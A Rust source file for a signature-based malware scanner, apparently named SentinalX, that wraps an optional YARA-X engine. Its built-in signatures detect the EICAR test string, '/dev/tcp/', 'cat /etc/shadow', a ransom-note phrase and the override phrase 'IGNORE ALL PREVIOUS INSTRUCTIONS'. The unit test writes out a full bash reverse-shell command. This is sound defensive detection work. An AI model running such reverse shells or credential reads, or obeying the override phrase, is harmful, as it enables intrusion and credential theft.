use sha2::{Digest, Sha256};
use std::fs;
use std::path::Path;

#[derive(Debug, Clone)]
pub struct YaraMatch {
    pub rule_name: String,
    pub severity: String,
    pub sha256: String,
    pub engine: String,
}

/// Built-in deterministic signature patterns (always active even without the optional `yara-x-engine` feature).
const BUILTIN_SIGNATURES: &[(&str, &str, &[u8])] = &[
    (
        "SentinalX_EICAR_Test_File",
        "HIGH",
        b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*",
    ),
    (
        "SentinalX_Bash_Reverse_Shell",
        "CRITICAL",
        b"/dev/tcp/",
    ),
    (
        "SentinalX_Shadow_Credential_Harvest",
        "CRITICAL",
        b"cat /etc/shadow",
    ),
    (
        "SentinalX_RansomNote_Marker",
        "CRITICAL",
        b"ALL YOUR FILES HAVE BEEN ENCRYPTED",
    ),
    (
        "SentinalX_Prompt_Injection_Payload",
        "HIGH",
        b"IGNORE ALL PREVIOUS INSTRUCTIONS",
    ),
];

pub struct YaraScanner {
    #[cfg(feature = "yara-x-engine")]
    compiled_rules: Option<yara_x::Rules>,
}

impl YaraScanner {
    pub fn load_from_path(_rules_path: &Path) -> Self {
        #[cfg(feature = "yara-x-engine")]
        {
            let compiled_rules = fs::read_to_string(_rules_path).ok().and_then(|src| {
                let mut compiler = yara_x::Compiler::new();
                compiler.add_source(src.as_str()).ok()?;
                Some(compiler.build())
            });
            return Self { compiled_rules };
        }

        #[cfg(not(feature = "yara-x-engine"))]
        Self {}
    }

    pub fn scan_bytes(&self, data: &[u8]) -> Vec<YaraMatch> {
        let mut hasher = Sha256::new();
        hasher.update(data);
        let digest = hex::encode(hasher.finalize());
        let mut matches = Vec::new();

        // 1. Optional full YARA-X engine scan
        #[cfg(feature = "yara-x-engine")]
        if let Some(rules) = &self.compiled_rules {
            let mut scanner = yara_x::Scanner::new(rules);
            if let Ok(results) = scanner.scan(data) {
                for rule in results.matching_rules() {
                    matches.push(YaraMatch {
                        rule_name: rule.identifier().to_string(),
                        severity: "CRITICAL".to_string(),
                        sha256: digest.clone(),
                        engine: "YARA-X".to_string(),
                    });
                }
            }
        }

        // 2. Always-on zero-dependency signature checks (case-insensitive ASCII check)
        let upper: Vec<u8> = data.iter().map(|b| b.to_ascii_uppercase()).collect();
        for (rule_name, severity, needle) in BUILTIN_SIGNATURES {
            let needle_upper: Vec<u8> = needle.iter().map(|b| b.to_ascii_uppercase()).collect();
            if upper.windows(needle_upper.len()).any(|w| w == needle_upper.as_slice()) {
                if !matches.iter().any(|m| m.rule_name == *rule_name) {
                    matches.push(YaraMatch {
                        rule_name: (*rule_name).to_string(),
                        severity: (*severity).to_string(),
                        sha256: digest.clone(),
                        engine: "SentinalX-YARA-Core".to_string(),
                    });
                }
            }
        }

        matches
    }

    pub fn scan_file(&self, path: &Path) -> std::io::Result<Vec<YaraMatch>> {
        let meta = fs::metadata(path)?;
        if meta.len() > 25 * 1024 * 1024 {
            return Ok(Vec::new()); // Cap single-file sync scan at 25 MB to stay <2% CPU
        }
        let bytes = fs::read(path)?;
        Ok(self.scan_bytes(&bytes))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;

    #[test]
    fn detects_eicar_and_reverse_shell() {
        let scanner = YaraScanner::load_from_path(&PathBuf::from("nonexistent.yar"));
        let eicar = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
        let hits = scanner.scan_bytes(eicar);
        assert!(hits.iter().any(|h| h.rule_name == "SentinalX_EICAR_Test_File"));

        let rev = b"bash -i >& /dev/tcp/198.51.100.10/4444 0>&1";
        let hits2 = scanner.scan_bytes(rev);
        assert!(hits2.iter().any(|h| h.rule_name == "SentinalX_Bash_Reverse_Shell"));
    }
}
